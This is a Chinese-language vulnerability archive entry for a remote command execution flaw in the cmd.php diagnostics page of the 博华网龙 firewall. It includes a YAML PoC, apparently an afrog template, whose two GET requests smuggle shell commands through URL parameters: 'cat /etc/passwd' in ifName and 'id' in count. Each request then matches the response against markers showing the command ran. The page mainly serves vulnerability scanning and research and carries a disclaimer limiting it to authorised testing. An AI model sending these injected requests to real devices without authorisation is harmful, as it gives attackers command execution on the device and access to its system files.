---
title: 'bohuangwanglong-cmd-php-rce: 博华网龙防火墙 cmd.php 远程命令执行漏洞(OEM)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 博华网龙防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuangwanglong-cmd-php-rce.yaml
biupoc_url: https://poc.biu.life/ti/DWx5nwevbHMj_RRDcQaZqLvIgt5mH6XNnNGhKqlGg_pGoQweUF0kll5TMF3zifValZazjD9xVRgh_feCMJ0WGUUMeR8avtNYZSb7rrYiwnue2x9zbd3NEELt5bB0SYVWVhMuX5tWrDWJIgHnsso-pJo
references:
- https://peiqi.wgpsec.org/wiki/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-cmd.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-3039.html
- https://www.saury.net/1780.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddpoc.com/DVB-2022-3307.html
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0105685
- https://github.com/DSO-Lab/pocscan
- https://github.com/SleepingBag945/dddd/releases
---

# bohuangwanglong-cmd-php-rce: 博华网龙防火墙 cmd.php 远程命令执行漏洞(OEM)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DWx5nwevbHMj_RRDcQaZqLvIgt5mH6XNnNGhKqlGg_pGoQweUF0kll5TMF3zifValZazjD9xVRgh_feCMJ0WGUUMeR8avtNYZSb7rrYiwnue2x9zbd3NEELt5bB0SYVWVhMuX5tWrDWJIgHnsso-pJo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：博华网龙防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

博华网龙防火墙 cmd.php 过滤不足，导致命令拼接执行远程命令"博华网龙防火墙"

## PoC

```yaml
id: bohuangwanglong-cmd-php-rce

info:
  name: 博华网龙防火墙 cmd.php 远程命令执行漏洞(OEM)
  author: zan8in
  severity: critical
  verified: true
  description: |-
    博华网龙防火墙 cmd.php 过滤不足，导致命令拼接执行远程命令
    "博华网龙防火墙"
  tags: bohuangwanglong,cmdphp,rce
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /diagnostics/cmd.php?action=arping&ifName=|cat /etc/passwd||
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  r1:
    request:
      method: GET
      path: /diagnostics/cmd.php?action=ping&count=||id||
    expression: response.status == 200 &&   "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_bohuangwanglong-cmd-php-rce-博华网龙防火墙-cmd-php-远程命令执行漏洞-oem.yaml`](../../pocs/2025/2025_bohuangwanglong-cmd-php-rce-博华网龙防火墙-cmd-php-远程命令执行漏洞-oem.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuangwanglong-cmd-php-rce.yaml
- https://peiqi.wgpsec.org/wiki/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-cmd.php-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-3039.html
- https://www.saury.net/1780.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddpoc.com/DVB-2022-3307.html
- http://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0105685
- https://github.com/DSO-Lab/pocscan
- https://github.com/SleepingBag945/dddd/releases
